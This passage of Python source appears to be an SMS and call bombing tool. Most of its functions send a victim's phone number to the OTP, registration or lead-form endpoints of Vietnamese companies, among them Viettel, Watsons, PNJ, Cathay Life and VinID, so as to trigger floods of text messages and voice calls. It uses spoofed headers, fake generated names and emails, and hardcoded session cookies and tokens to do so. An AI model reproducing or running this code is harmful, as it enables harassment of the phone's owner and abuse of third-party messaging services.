    json_data = {"channel": 10, "UserName": phone, "Type": 1, "OtpChannel": 1}
    _req('vinwonders', "POST", 'https://booking-identity-api.vinpearl.com/api/frontend/externallogin/send-otp', headers=headers, json=json_data)


def viettelpost():
    cookies = {
        "QUIZIZZ_WS_COOKIE": "id_192.168.12.141_15001",
        ".AspNetCore.Antiforgery.XvyenbqPRmk": "CfDJ8ASZJlA33dJMoWx8wnezdv-ldmCeCauiRwoNjbMuIi_12RwO7MX0bWiH1o0iU8D3b4WYfRUPQnjqeIiIpn3XmYRFi_KAJ99Y0oUQzmpZyla6brgkixhji6p2GHBun7BmyV5E_Ktge00TOT2nKbyulVM",
        "_ga": "GA1.1.283730043.1722475009",
    }
    headers = {
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
        "Accept-Language": "vi-VN,vi;q=0.9,en-US;q=0.8,en;q=0.7",
        "Cache-Control": "max-age=0",
        "Connection": "keep-alive",
        "Content-Type": "application/x-www-form-urlencoded",
        "Origin": "null",
        "Sec-Fetch-Dest": "document",
        "Sec-Fetch-Mode": "navigate",
        "Sec-Fetch-Site": "same-origin",
        "Upgrade-Insecure-Requests": "1",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36 OPR/112.0.0.0",
        "sec-ch-ua": '"Not/A)Brand";v="8", "Chromium";v="126", "Opera";v="112"',
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
    }
    data = {
        "FormRegister.FullName": "quoc tien huy",
        "FormRegister.Phone": phone,
        "FormRegister.Password": "123123aA",
        "FormRegister.ConfirmPassword": "123123aA",
        "FormRegister.IsRegisterFromPhone": "True",
        "__RequestVerificationToken": "CfDJ8ASZJlA33dJMoWx8wnezdv-9JDAZiojDWGeKRvEUJqdyE128lDNBqZyxK9-1bDuTNAgW17qbK9uBU6V-VwQFZywRBM06-A6m7VU2ACjP9_OVf1RWEqp2aTwboyIFSzmLAXCbIuwwASKM6jHPCb2IAJ0",
    }
    _req('viettelpost', "POST", 'https://id.viettelpost.vn/Account/SendOTPByPhone', cookies=cookies, headers=headers, data=data, timeout=25)


def king13():
    headers = {
        "accept": "application/json, text/plain, */*",
        "accept-language": "vi-VN",
        "content-type": "application/json; charset=UTF-8",
        "origin": "https://booking.vinwonders.com",
        "priority": "u=1, i",
        "sec-ch-ua": '"Chromium";v="130", "Google Chrome";v="130", "Not?A_Brand";v="99"',
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "cross-site",
        "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",
    }
    json_data = {
        "channel": 10,
        "UserName": phone,
        "Type": 1,
        "OtpChannel": 1,
    }
    _req('king13', "POST", 'https://booking-identity-api.vinpearl.com/api/frontend/externallogin/send-otp', headers=headers, json=json_data, timeout=15)


def king4():
    headers = {
        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
        "accept-language": "vi,en-US;q=0.9,en;q=0.8,fr-FR;q=0.7,fr;q=0.6",
        "cache-control": "max-age=0",
        "content-type": "application/x-www-form-urlencoded",
        "cookie": "_cdp_user_new; _gcl_au=1.1.1539180309.1734704886; au_id=1711837792; _asm_uid=1711837792; _ac_au_gt=1734704885956; CDPI_VISITOR_ID=cfdb810a-112d-4508-bdf5-328e94772429; _tt_enable_cookie=1; _ttp=FgcRd1T1_6lz67t0qurGtPCWP60.tt.2; CDPI_RETURN=Return; _utm_objs=eyJzb3VyY2UiOiJjaXR5YWRzIiwibWVkaXVtIjoiY3BhIiwiY2FtcGFpZ24iOiJrNTRnR0UiLCJj%0D%0Ab250ZW50IjoiIiwidGVybSI6IiIsInR5cGUiOiJkaXJlY3QiLCJ0aW1lIjoxNzM0NzA1MDYwOTcw%0D%0ALCJjaGVja3N1bSI6IioifQ%3D%3D; _atm_objs=eyJzb3VyY2UiOiJpbWMtZy1jb2MtY29jLXNlYXJjaCIsIm1lZGl1bSI6ImNwYyIsImNhbXBhaWdu%0D%0AIjoiQXdvLVE0IiwiY29udGVudCI6IjQ0ODcxOTQwIiwidGVybSI6Im5oJUUxJUJBJUFCbiUyMGMl%0D%0ARTElQkElQTd1JTIwaCVDMyVCNG4iLCJ0eXBlIjoiYXNzb2NpYXRlX3V0bSIsImNoZWNrc3VtIjoi%0D%0AKiIsInRpbWUiOjE3MzQ4MzgyMTIxNTN9; _pk_ref.564990245.4a15=%5B%22Awo-Q4%22%2C%22nh%E1%BA%ABn%20c%E1%BA%A7u%20h%C3%B4n%22%2C1734838212%2C%22https%3A%2F%2Fcontext.qc.coccoc.com%2F%22%5D; _pk_ses.564990245.4a15=*; utm_notifications=%7B%22utm_source%22%3A%22imc-g-coc-coc-search%22%2C%22utm_medium%22%3A%22cpc%22%2C%22utm_content%22%3A%2244871940%22%2C%22utm_campaign%22%3A%22Awo-Q4%22%2C%22aff_sid%22%3A%22%22%7D; CDPI_SESSION_ID=89233897-fae2-4cd7-9255-dd3342921ede; _asm_visitor_type=r; _cdp_cfg=1; cdp_session=1; _gid=GA1.3.968284004.1734838216; _gat_UA-26000195-1=1; _clck=1gqcnrc%7C2%7Cfrx%7C0%7C1815; recently_products=null; _ga_K1CDGBJEK0=GS1.1.1734838215.2.0.1734838229.0.0.0; _asm_ss_view=%7B%22time%22%3A1734838214172%2C%22sid%22%3A%225683956380156401%22%2C%22page_view_order%22%3A2%2C%22utime%22%3A%222024-12-22T03%3A30%3A30%22%2C%22duration%22%3A16228%7D; _clsk=1x6x9aw%7C1734838230898%7C2%7C1%7Cq.clarity.ms%2Fcollect; _pk_id.564990245.4a15=1711837792.1734704886.2.1734838231.1734838212.; _ac_client_id=1711837792.1734838232; _ac_an_session=zmzlzrzgzqzmzlzgzrzjzizmzlznzjzizdzizkzizizrzgzkzkzqzhzdzizkzgznzrzgzrzhzgzhzdzizdzizkzgznzrzgzrzhzgzhzdzizkzgznzrzgzrzhzgzhzdzizdzlzizdzizd2f27zdzgzdzlzmzkzjzlzdzd3cz62qznz62szq2725z83626271x; _ga_3S12QVTD78=GS1.1.1734838213.2.1.1734838231.42.0.0; _ga=GA1.3.587610544.1734704887; _ga_TN4J88TP5X=GS1.3.1734838216.2.1.1734838231.45.0.0; XSRF-TOKEN=eyJpdiI6IjNNclE5UTNuamx1ZkJ1YlE0QzdxRGc9PSIsInZhbHVlIjoieEFSU1VYNStlY1FVWGJ2SkxLU0Y0ajJja2Z5M1oyVDhjL3YvREdVc1FyVVRidVdKaXhtTS9NR3ZSNldtL0l2Qi9tbFl5ckpMbWV0STBpODd4OFFJUnhLSGhaVHJDbWpEVEJRY3doWGVjUDlncThjUGVSS0pSMjJVVG1Ea3VVYkoiLCJtYWMiOiIzZDU2YTY1YmVlMmJiZGNkYzQwZDZlOWFlNGM1MmM5YTI5NGE5YmE5MjQ1N2E2NTg5M2E2YTAyYTgyNDk1YmQ2IiwidGFnIjoiIn0%3D; mypnj_session=eyJpdiI6IjNORDNqYWNqejl5WmtXakdpdkltbXc9PSIsInZhbHVlIjoiYXUxK3NaQXhhcmJabkdyRXR1TWR2VVJxWTBnYUxPN1o2M2I3VmEvcS96STlYUjloanNBb2krUkpJS2E3bHl5Q3JxS3hyL04zNW5rSnhyT2xBbnd6Wm5oTmcvMWsrTFNNcHNhdVdHTEJ2b0ZGL3hkNjZoQkpHMitzS21GRWV0R08iLCJtYWMiOiIzMzVmNDcwY2UxYmIyNGE2M2JjMmJlZTIwOTM0NzQ2YjdjOTE3M2QwOWM0ZWZlYmUwNThjY2M0NmQ4ODJmYzAxIiwidGFnIjoiIn0%3D; _ga_FR6G8QLYZ1=GS1.1.1734838213.2.1.1734838238.0.0.0",
        "origin": "https://www.pnj.com.vn",
        "priority": "u=0, i",
        "referer": "https://www.pnj.com.vn/customer/login",
        "sec-ch-ua": '"Chromium";v="130", "Google Chrome";v="130", "Not?A_Brand";v="99"',
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "document",
        "sec-fetch-mode": "navigate",
        "sec-fetch-site": "same-origin",
        "sec-fetch-user": "?1",
        "upgrade-insecure-requests": "1",
        "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",
    }
    data = {
        "_method": "POST",
        "_token": "Ep2Eu31PveWUdQdZk0Jkk0OKtve59Dj87iEe2Egv",
        "type": "sms",
        "phone": phone,
    }
    _req('king4', "POST", 'https://www.pnj.com.vn/customer/otp/request', headers=headers, data=data, timeout=15)


def king6():
    cookies = {
        "dtCookie": "v_4_srv_36_sn_78389D143AE67D0166F10A549E950094_perc_100000_ol_0_mul_1_app-3Aa156527b274862dd_0",
        "PIM-SESSION-ID": "KeLTcCvBcFaAM7Ks",
        "ROUTE": ".api-6df67c4656-d6j6p",
        "AKA_A2": "A",
        "ak_bmsc": "E31AE1DCC8A5D8FB8538C991DE43DD4C~000000000000000000000000000000~YAAQyb0oFxTKab6QAQAAjFCE2Rjt8BLAhfR7mZCaJ7IABI/6nBYaj36Db0p6ZJDzG4KhkHXFPqZ+TnrJxNPp4QtxpGiNRy9IKWXIvkcbRaERswfeqZes6xN9l1tyZ9tnVqvGNxY6fWmj7bJ/wAqBmbn5nkthNqsOV248fyk0H2mnRw3a0cIWX4LNQFoPCYLwev0IjF5zAUaqdt9br3QIWk13QlTGmHkD9Zg0fcm17eh9ZiovLu+OxNX8+qm0WFfJ42UiWcntVhKCgAyle7Bt5+/YeKGSZBPvEWp8Z7pHm74JBvOjVnNUyQhHiu1G5MLaQ562LdPZQ6HlBlzKpXQz8hljtJGmaqO1ZQub5Uw8krLkElS252p4dArEACm3NIKvFiR5FgcGCk0UXFX0",
        "authorization": "eIoVNH5XuB4bIiORjaaVO1iXwSU",
        "token_type": "guest",
        "bm_mi": "E2BE16B4175E923DABE3D82FBFF24664~YAAQyb0oF2Hjab6QAQAAN3uE2RgWjYGGJ8/uZoZObQVn1GO7IzJvpNTQqMJ33/xmfZhwdecFR3pZIrqQ6/hKiWsQcf7lkJBbLSAvwZ5XospWLtNcpsq58b1aBEPEL5VTicWc2Y0B27B1ehuBPTQaLBtz57IBvCiU7dImV33WirAOpq4wzpdHplX/ORU+ZvS1VveWGSDeWdBKyLi33cNInyM4lk0BXQT/Rd1cmhefuU2PK3D7S+oM86KiB6FUpnhaMH8du102SXZzAmELLItlAaR79Pgq7oX1pMjlC13gtNSSrd+88JTPT5HcK6fLuABMoK6/gRu6ZyMw~1",
        "_abck": "2EF1DA00357C893E967384BA03295C65~0~YAAQ31JNGxgxINmQAQAAGrmE2QzWa3gzvT6muyPn3xQyG66nWtsjmmz56fF161mJuOXOni/D1IiTzKVDPx6j58OfS7doDfha8HL37VbG5Xd3sTBiEQCOqO6qKdCPM+ldNYZQXfS06JbrCDjT5tmBX4MQAJ19emvH+u5757kK+WeNDROEKhmsqW/D/3jV3YI2perZITclDJxuuzEJKb33DGcc2EqLjRX7zzenCx0PyHUo60WvrR68rbo1hmzXy7o88P/wPBtfhKE2g2XHW7jaLDw3vpZvC2pg+QDS8MQMctG+JDbn6O/mi73YWqg3mBUonKzDs9k970iXZOsGSMYfzjrJM6Pkt8A5tW1a79TmH7c+FeprSaQb5SFDGtynUy0oM26QSNLFnamCcUdtQWnGtalq5WOA2MwEfVo7uL0vWaSNG4wr43FS+v4v/P4ylpx4o10TDcWCVVQJnzphjyhwxCR9i2b8WmbKKis8WH7tls3JspZbrRwbOg==~-1~-1~-1",
        "bm_sv": "65A51408418F3652B39E8481B85F70F3~YAAQ31JNGxkxINmQAQAAGrmE2RgTmiy1bNYdgQ4OjVlKLE7jmNL2DWFFfLF2mhgB1U2RGfPziEY3IYs2fKuknLfWZPEGvEZbSCKaqtoDgeT8Olk4p8YddYovOJ4S91mchuMPD2c0uOCKPLsMyc1SN2/ailEI+zLIn+S38H01hI+cTm30BM0ut7i1ueHR6SPFi9KpgZShseXoIn26/jAj4F6axZaLc3wLA5GQaEBcRsUGBbxTtA1aeMKtY9sIKl475w==~1",
        "bm_sz": "38994E99080E4985C36D7F989AEB7C92~YAAQ31JNGxoxINmQAQAAG7mE2RidSEMD/NtmBF9EO4NMTjX7d4awNQFjWTKEMuyzzi2BeaemzAuTOhgMAIPbOQiEjHfkN4C7S/z8uy4EfOdlRUNrny86trif+7fc9EtWIhmmJAbXv0+wOTXn8nVwgtKLWdtF2phFNfOkHtCEp5vT1fPcy48wj0LvXUrQk79lHolDtz/RHK1AiYu7k6an3/Kr21zMiK3+73jr43XGIPF9PZkWyvGREnG2fwYSQfb5b2l+NxMxVnANG/vVzOhBhHvYKE03/eGUgbIbM6OGzkeWovx284X0BrUXkKGzaWXpxTg69k/y+Enu0t+cyEkDZf8EjnJL7yRPk7RDPJ1LM75CjY+scUUVkrs7dqe10RIdC5l2R9lcDSZ7CzQXMbMirxuPfC96MS+E2doINPeHBIZUFyZCWnaKYRHzRB6uxQ==~4277571~3687480",
    }
    headers = {
        "accept": "application/json, text/plain, */*",
        "accept-language": "vi-VN,vi;q=0.9,en-US;q=0.8,en;q=0.7",
        "authorization": "bearer eIoVNH5XuB4bIiORjaaVO1iXwSU",
        "cache-control": "no-cache, no-store, must-revalidate, post-check=0, pre-check=0",
        "content-type": "application/json",
        "expires": "0",
        "if-modified-since": "Mon, 22 Jul 2024 08:17:50 GMT",
        "origin": "https://www.watsons.vn",
        "pragma": "no-cache",
        "priority": "u=1, i",
        "queue-target": "https://www.watsons.vn/vi/register",
        "queueit-target": "https://www.watsons.vn/vi/register",
        "referer": "https://www.watsons.vn/",
        "sec-ch-ua": '"Not/A)Brand";v="8", "Chromium";v="126", "Opera";v="112"',
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "same-site",
        "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36 OPR/112.0.0.0",
        "vary": "*",
    }
    params = {
        "formId": "registrationOTPForm_Web3",
        "lang": "vi",
        "curr": "VND",
    }
    json_data = {
        "uid": "",
        "action": "REGISTRATION",
        "countryCode": "84",
        "target": phone,
        "type": "SMS",
    }
    _req('king6', "POST", 'https://api.watsons.vn/api/v2/wtcvn/otpToken', params=params, cookies=cookies, headers=headers, json=json_data, timeout=15)


def vttelecom():
    headers = {
        "accept": "application/json, text/plain, */*",
        "accept-language": "vi-VN,vi;q=0.9,en-US;q=0.8,en;q=0.7",
        "origin": "https://vietteltelecom.vn",
        "referer": "https://vietteltelecom.vn/",
        "sec-ch-ua": '"Not/A)Brand";v="8", "Chromium";v="126", "Opera";v="112"',
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "cross-site",
        "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36 OPR/112.0.0.0",
    }
    try:
        requests.post(
            "https://apigami.viettel.vn/mvt-api/myviettel.php/getOtp",
            params={"lang": "vi", "msisdn": phone, "type": "register"},
            headers=headers,
        )
        r = requests.post(
            f"https://apigami.viettel.vn/mvt-api/myviettel.php/getOTPLoginCommon?lang=vi&phone={phone}&actionCode=myviettel:%2F%2Flogin_mobile&typeCode=DI_DONG&type=otp_login",
            headers=headers,
        )
        _log("vttelecom", r.status_code < 400, r.status_code)
    except Exception as e:
        _log("vttelecom", False, err=e)


def otp7():
    NAME = f"{random.choice(ho)} {random.choice(ten)}"
    form_event_id = f"ladi.{int(time.time()*1000)}.{random.randint(10**10, 10**11-1)}"
    gclid = f"CjwKCAjwyMnNBhBNEiwA-Kcguye9KoB54bltZlFsw3V-X-vz6J9ra-p-Qdk2Rhn_337127ACq6iLsxoC_{random.randint(1000, 9999)}QAvD_BwE"
    headers = {
        "Host": "api1.ldpform.com",
        "Accept": "*/*",
        "Sec-Fetch-Site": "cross-site",
        "Accept-Language": "vi-VN,vi;q=0.9",
        "Accept-Encoding": "gzip, deflate, br",
        "Sec-Fetch-Mode": "cors",
        "Content-Type": "application/json",
        "Origin": "https://brand.lavenderbychang.com",
        "User-Agent": "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148",
        "Referer": "https://brand.lavenderbychang.com/",
        "Connection": "keep-alive",
        "Sec-Fetch-Dest": "empty",
    }
    json_data = {
        "form_config_id": "624674514bbb65005b674edd",
        "ladi_form_id": "FORM503",
        "ladipage_id": "67596872ff2f090134da3e6d",
        "tracking_form": [
            {
                "name": "url_page",
                "value": f"https://brand.lavenderbychang.com/ctkm-lavender?gclid={gclid}",
            },
            {"name": "utm_source", "value": ""},
            {"name": "utm_medium", "value": ""},
            {"name": "utm_campaign", "value": ""},
            {"name": "utm_term", "value": ""},
            {"name": "utm_content", "value": ""},
            {"name": "variant_url", "value": ""},
            {"name": "variant_content", "value": ""},
        ],
        "form_data": [
            {"name": "name", "value": NAME},
            {"name": "phone", "value": phone},
            {"name": "gclid_field", "value": gclid},
        ],
        "data_key": None,
        "status_send": 2,
        "merge_address": False,
        "total_revenue": 0,
        "time_zone": 7,
        "event_id": form_event_id,
    }
    _req('otp7', "POST", 'https://api1.ldpform.com/sendform', headers=headers, json=json_data, timeout=15)


def vtmoney():
    cookies = {
        "_cfuvid": "IbrAhg9ruybk5tvcyo2YDibVieT0lAMzt5HRVyDkd8U-1748153577558-0.0.1.1-604800000"
    }
    headers = {
        "host": "api8.viettelpay.vn",
        "content-type": "application/json",
        "accept": "*/*",
        "app-version": "8.8.28",
        "product": "VIETTELPAY",
        "type-os": "ios",
        "accept-encoding": "gzip;q=1.0, compress;q=0.5",
        "accept-language": "vi",
        "imei": "70B0EA3D-7FC0-45BA-8303-E83D802C004B",
        "device-name": "iPhone",
        "user-agent": "Viettel Money/8.8.28 (com.viettel.viettelpay; build:2; iOS 18.3.2) Alamofire/4.9.1",
        "os-version": "18.3.2",
        "authority-party": "APP",
    }
    headers.update(random_headers())
    try:
        r = requests.post(
            "https://api8.viettelpay.vn/customer/v2/accounts/register",
            cookies=cookies,
            headers=headers,
            json={"identityType": "msisdn", "type": "REGISTER", "identityValue": phone},
            verify=False,
        )
        _log("vtmoney", r.status_code < 400, r.status_code)
    except Exception as e:
        _log("vtmoney", False, err=e)


def aio():
    cookies = {
        "form_key": "aPAWCBzqh0CcyXpJ",
        "PHPSESSID": "5pcdppq40anu7l2ccb2k2cajk8",
        "city_id": "1",
        "district_id": "1",
    }
    headers = {
        "accept": "*/*",
        "accept-language": "vi,en-US;q=0.9,en;q=0.8",
        "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
        "origin": "https://aiosmart.com.vn",
        "referer": "https://aiosmart.com.vn/customer/account/login/",
        "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
        "x-requested-with": "XMLHttpRequest",
    }
    data = {
        "login[otp]": "",
        "login[telephone]": phone,
        "login[username]": "Chó Đẻ",
        "confirm": "on",
        "form_key": "aPAWCBzqh0CcyXpJ",
    }
    _req('aio', "POST", 'https://aiosmart.com.vn/advancedlogin/login/sendOtpRegister/', cookies=cookies, headers=headers, data=data)


def bibo():
    headers = {
        "accept": "application/json, text/plain, */*",
        "accept-language": "vi,en-US;q=0.9,en;q=0.8",
        "content-type": "application/json",
        "origin": "https://bibomart.com.vn/dang-nhap.html",
        "sec-ch-ua": '"Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"',
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "cross-site",
        "user-agent": "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1",
    }
    try:
        r = requests.post(
            "https://prod.bibomart.net/customer_account/v2/otp/send",
            headers=headers,
            json={"phone": phone, "type": 1},
        )
        _log("bibo", r.status_code < 400, r.status_code)
    except Exception as e:
        _log("bibo", False, err=e)


def ppppp():
    random_email = generate_random_email()
    cookies = {
        "TS01f67c5d": "0110512fd75d28cd8dca1406809047fa9a58228de78dc79d02c4c49bc535883d25523c8e55da9b48b384d5b6079c27bc2d0868d555",
        "JSESSIONID": "THOPYGZhRHw2dbp13m5nY72O.06283f0e-f7d1-36ef-bc27-6779aba32e74",
        "INITSESSIONID": "027279fa9c4b49c532cab7766a507b45",
    }
    headers = {
        "Accept": "*/*",
        "Accept-Language": "vi-VN,vi;q=0.9,en-US;q=0.8,en;q=0.7",
        "Connection": "keep-alive",
        "Content-Type": "application/x-www-form-urlencoded;charset=UTF-8",
        "Origin": "https://www.cathaylife.com.vn",
        "Referer": "https://www.cathaylife.com.vn/CPWeb/portal/register",
        "Sec-Fetch-Dest": "empty",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Site": "same-origin",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36 OPR/115.0.0.0",
        "X-Requested-With": "XMLHttpRequest",
    }
    data = {
        "phone": phone,
        "email": random_email,
        "LINK_FROM": "signUp2",
        "CUSTOMER_NAME": "John Davis",
        "memberID": "",
        "POL_HOLDER_NUM": "undefined",
        "LANGS": "vi_VN",
    }
    _req('ppppp', "POST", 'https://www.cathaylife.com.vn/CPWeb/servlet/HttpDispatcher/CPZ1_0110/sendOTP', cookies=cookies, headers=headers, data=data)


def ppppppp():
    random_email = generate_random_email()
    cookies = {
        "TS01f67c5d": "0110512fd75d28cd8dca1406809047fa9a58228de78dc79d02c4c49bc535883d25523c8e55da9b48b384d5b6079c27bc2d0868d555",
        "JSESSIONID": "THOPYGZhRHw2dbp13m5nY72O.06283f0e-f7d1-36ef-bc27-6779aba32e74",
        "INITSESSIONID": "027279fa9c4b49c532cab7766a507b45",
    }
    headers = {
        "Accept": "*/*",
        "Accept-Language": "vi-VN,vi;q=0.9,en-US;q=0.8,en;q=0.7",
        "Connection": "keep-alive",
        "Content-Type": "application/x-www-form-urlencoded;charset=UTF-8",
        "Origin": "https://www.cathaylife.com.vn",
        "Referer": "https://www.cathaylife.com.vn/CPWeb/portal/register",
        "Sec-Fetch-Dest": "empty",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Site": "same-origin",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36 OPR/115.0.0.0",
        "X-Requested-With": "XMLHttpRequest",
    }
    data = {
        "memberMap": f'{{"userName":"{random_email}","password":"123123aA@","birthday":"12/12/1999","certificateNumber":"001304056221","phone":"{phone}","email":"quadeptraai@gmail.com","LINK_FROM":"signUp2","memberID":"","CUSTOMER_NAME":"John Davis"}}',
        "OTP_TYPE": "P",
        "LANGS": "vi_VN",
    }
    _req('ppppppp', "POST", 'https://www.cathaylife.com.vn/CPWeb/servlet/HttpDispatcher/CPZ1_0110/reSendOTP', cookies=cookies, headers=headers, data=data)


def sms2():
    if phone.startswith("0"):
        formatted = f"+84{phone[1:]}"
    else:
        formatted = phone
    headers = {
        "Accept": "application/json",
        "Content-Type": "application/json; charset=utf-8",
        "anonymous_id": "91b4b8dc-c106-4627-b89b-645e9bd27ea9",
        "x-channel": "updOMeRVjaRzLNT",
        "x-device-id": "46cca99d-a759-4e4b-a35d-dc148fe385b2",
        "X-Device-UUID": "46cca99d-a759-4e4b-a35d-dc148fe385b2",
        "X-Request-ID": "f8341c7e-4065-4f11-b1f6-a75c5792a05e",
        "unique_id": "93679d53-d542-4b81-86a5-252ebe02cd91",
        "Accept-Language": "vi",
    }
    try:
        r = requests.post(
            "https://apex.vinid.net/oneid/iam/v1/otp/sms/request",
            headers=headers,
            json={"phone_number": formatted, "is_register": True},
            timeout=15,
        )
        _log("sms2", r.status_code < 400, r.status_code)
    except Exception as e:
        _log("sms2", False, err=e)


def sms5():
    NAME = f"{random.choice(ho)} {random.choice(ten)}"
    random_email = generate_random_email()
    headers = {
        "Content-Type": "application/json",
        "LADI_CLIENT_ID": "e1a1ba37-a6be-4487-78f8-0922c91300d4",
        "LADI_PAGE_VIEW": "7",
        "User-Agent": "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148",
    }
    params = {
        "name": NAME,
        "phone": phone,
        "email": random_email,
        "branch": "HN: 107 Xuân La, Xuân Đỉnh, Bắc Từ Liêm [142]",
        "job_title": "Sinh viên năm 3,4 [6]",
        "message": "",
        "brand_id": "1",
        "link_source": "https://khoahoc.ielts-fighter.com/trung-tam-ielts-v4",
        "source": "google_ads",
        "campaign_id": "72",
        "gad_source": "1",
        "gad_campaignid": "21595334625",
        "gbraid": "0AAAAAC4uUsv56SqkiCopada3pmUs3spQP",
        "gclid": "Cj0KCQiA8KTNBhD_ARIsAOvp6DK8fVt0vsu9A5vTtWCG_hdsuzeAaKcLIttHPKzHfjomfaFK0K0AT8QaAjBpEALw_wcB",
        "cart_quantity": "0",
    }
    payload = {
        "event": "PageView",
        "store_id": "5b57f38472976020da8e5611",
        "time_zone": 7,
        "domain": "khoahoc.ielts-fighter.com",
        "url": "https://khoahoc.ielts-fighter.com/thank-you",
        "ladipage_id": "6181320170f24600200bb7c7",
        "publish_platform": "LADIPAGEDNS",
        "data": [],
        "tracking_page": True,
    }
    _req('sms5', "POST", 'https://a.ladipage.com/event', headers=headers, params=params, json=payload)


def uudai():
    NAME = f"{random.choice(ho)} {random.choice(ten)}"
    params = {
        "name": NAME,
        "phone": phone,
        "products": "Thẩm Mỹ Mắt",
        "cart_quantity": 0,
    }
    full_url = BASE_URL + "?" + urlencode(params)
    common_headers = {
        "User-Agent": "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
        "Accept": "application/json, text/plain, */*",
        "Accept-Language": "vi-VN,vi;q=0.9,en-US;q=0.8,en;q=0.7",
        "Origin": "https://uudai.seoulcenter.com.vn",
        "Referer": full_url,
    }
    try:
        s = requests.Session()
        s.headers.update(common_headers)
        s.post(
            "https://a.ladipage.com/event",
            json={
                "event": "PageView",
                "store_id": "5977f59d1abc544991d43c5b",
                "time_zone": 7,
                "domain": "uudai.seoulcenter.com.vn",
                "url": full_url,
                "ladipage_id": "6985595d7beb82001297bf6c",
                "publish_platform": "LADIPAGEDNS",
                "data": [],
                "tracking_page": True,
            },
            headers={
                "Content-Type": "application/json",
                "LADI_CLIENT_ID": "d2d19e70-fbbc-4a64-6f3d-258daa7593b4",
                "LADI_PAGE_VIEW": "1",
            },
            timeout=15,
        )
        r = s.get(
            full_url,
            headers={
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"
            },
            timeout=15,
        )
        _log("uudai", r.status_code < 400, r.status_code)
    except Exception as e:
        _log("uudai", False, err=e)




def call10():
    headers = {
        "Accept-Language": "vi",
        "User-Agent": "android",
        "App-Version": "2.1.2",
        "App-ID": "A18566",
        "Access-Token": "",
        "Country": "Vietnam",
        "Language": "vi_VN",
        "Host": "vaypay88.com",
        "Connection": "Keep-Alive",
        "Accept-Encoding": "gzip",
    }
    headers.update(random_headers())
    try:
        r = requests.get(
            "https://vaypay88.com/api/scone-app/register/otp",
            params={"phone": phone, "type": "LOGIN_OR_REGISTER", "sendType": "VOICE"},
            headers=headers,
        )
        _log("call10", r.status_code < 400, r.status_code)
    except Exception as e:
        _log("call10", False, err=e)


def unica():
    phone_chuyen_doi = phonet(phone)
    random_email = generate_random_email()
    headers1 = {
        "Host": "id.unica.vn",
        "accept": "application/json",
        "content-type": "application/json",
        "user-agent": "Unica/1 CFNetwork/1335.0.3.4 Darwin/21.6.0",
        "accept-language": "vi-VN,vi;q=0.9",
    }
    try:
        requests.post(
            "https://id.unica.vn/api/users",
            headers=headers1,
            json={
                "full_name": "huytrrrrddf",
                "email": random_email,
                "password": "tttyyyuuu",
                "phone": phone_chuyen_doi,
            },
            verify=False,
            timeout=8,
        )
        headers2 = {**headers1}
        headers2.update(random_headers())
        r = requests.post(
            "https://id.unica.vn/api/get-pin-code",
            headers=headers2,
            json={"phone": phone_chuyen_doi},
            verify=False,
            timeout=8,
        )
        _log("unica", r.status_code < 400, r.status_code)
    except Exception as e:
        _log("unica", False, err=e)


def debug_request():
    cookies = {
        "__sbref": "hgpyjywadlykgkoiavkyouqetxuxcpwhpxdqandf",
        "_cabinet_key": "SFMyNTY.g3QAAAACbQAAABBvdHBfbG9naW5fcGFzc2VkZAAFZmFsc2VtAAAABXBob25lbQAAAAs4NDkxNDkwMTk2Ng.nD_8NLs-CZ7IqIV4JqSpmnAsPVAC0r0WuzMgua9OO1U",
    }
    headers_get = {
